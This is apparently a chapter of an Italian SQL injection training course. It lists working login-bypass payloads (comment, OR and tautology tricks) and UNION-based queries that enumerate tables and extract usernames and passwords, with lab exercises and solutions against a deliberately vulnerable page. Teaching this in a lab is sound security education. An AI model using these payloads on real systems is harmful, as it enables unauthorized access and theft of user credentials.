# 🎯 Capitolo 4: Tecniche SQL Injection Base

## Bypass dell'Autenticazione

L'attacco SQL injection più comune: bypassare i form di login.

### Tecnica 1: Bypass Basato su Commenti

**Query Target:**
```sql
SELECT * FROM utenti WHERE username='INPUT' AND password='INPUT'
```

**Payload Attacco:**
```sql
-- Payload 1: Commenta controllo password
Username: admin' --
Password: qualsiasi

Risultato: SELECT * FROM utenti WHERE username='admin' -- ' AND password='qualsiasi'

-- Payload 2: Commento hash (MySQL)
Username: admin' #
Password: qualsiasi

-- Payload 3: Commento multi-riga
Username: admin' /*
Password: */ OR '1'='1
```

### Tecnica 2: Bypass Basato su OR

**Payload Attacco:**
```sql
-- Condizione sempre vera
Username: ' OR '1'='1
Password: ' OR '1'='1

Risultato: SELECT * FROM utenti WHERE username='' OR '1'='1' AND password='' OR '1'='1'

-- OR con commento
Username: ' OR 1=1 --
Password: qualsiasi
```

### Tecnica 3: Bypass Basato su Tautologia

```sql
' OR 'x'='x
' OR 'a'='a
') OR ('1'='1
admin' OR '1'='1' --
```

## Estrazione Dati

### Injection Basata su UNION

**Step 1: Trova numero colonne**
```sql
' ORDER BY 1 --
' ORDER BY 2 --
' ORDER BY 3 --
```

**Step 2: Trova colonne vulnerabili**
```sql
' UNION SELECT NULL, NULL, NULL --
' UNION SELECT 1, 2, 3 --
```

**Step 3: Estrai dati**
```sql
-- Versione database
' UNION SELECT NULL, @@version, NULL --

-- Database corrente
' UNION SELECT NULL, database(), NULL --

-- Lista tabelle
' UNION SELECT NULL, table_name, NULL FROM information_schema.tables --

-- Estrai dati utente
' UNION SELECT NULL, username, password FROM utenti --
```

## Esercizio Lab 4.1: Bypass Autenticazione

**Obiettivo:** Bypassare il login sulla pagina vulnerabile

**Task:**
1. Apri `/vulnerabile/login.php`
2. Prova ogni tecnica di bypass
3. Documenta i payload riusciti
4. Spiega perché ognuno ha funzionato

**Soluzioni Esempio:**
```
Test 1: Bypass Commento
Username: admin' --
Password: (vuoto)
Risultato: ✅ Successo - Login come admin
Spiegazione: Commento termina query dopo controllo username

Test 2: Bypass OR
Username: ' OR '1'='1
Password: ' OR '1'='1
Risultato: ✅ Successo - Login come primo utente
Spiegazione: Condizione OR rende vera l'intera clausola WHERE
```

## Sfide Pratiche

### Sfida 1: Bypass Base
**Difficoltà:** ⭐ Facile

```php
$query = "SELECT * FROM utenti WHERE username='$user' AND password='$pass'";
```

**Obiettivo:** Login senza conoscere la password

**Soluzione:** `Username: admin' -- | Password: qualsiasi`

### Sfida 2: Estrazione UNION
**Difficoltà:** ⭐⭐⭐ Difficile

**Obiettivo:** Estrai tutti username e password

**Soluzione:**
```sql
Step 1: Determina colonne
?id=1 ORDER BY 1 --
?id=1 ORDER BY 2 --
?id=1 ORDER BY 3 --

Step 2: Estrai dati
?id=1 UNION SELECT username, password, email FROM utenti --
```

## Punti Chiave

- ✅ Il bypass basato su commenti è la tecnica più semplice
- ✅ Le condizioni OR creano istruzioni sempre vere
- ✅ UNION permette estrazione dati da altre tabelle
- ✅ ORDER BY aiuta a determinare il numero di colonne
- ✅ information_schema rivela la struttura del database

---

**[← Precedente: Capitolo 3](03-identificazione-vulnerabilita.md)** | **[Successivo: Capitolo 5 →](05-meccanismi-difesa.md)**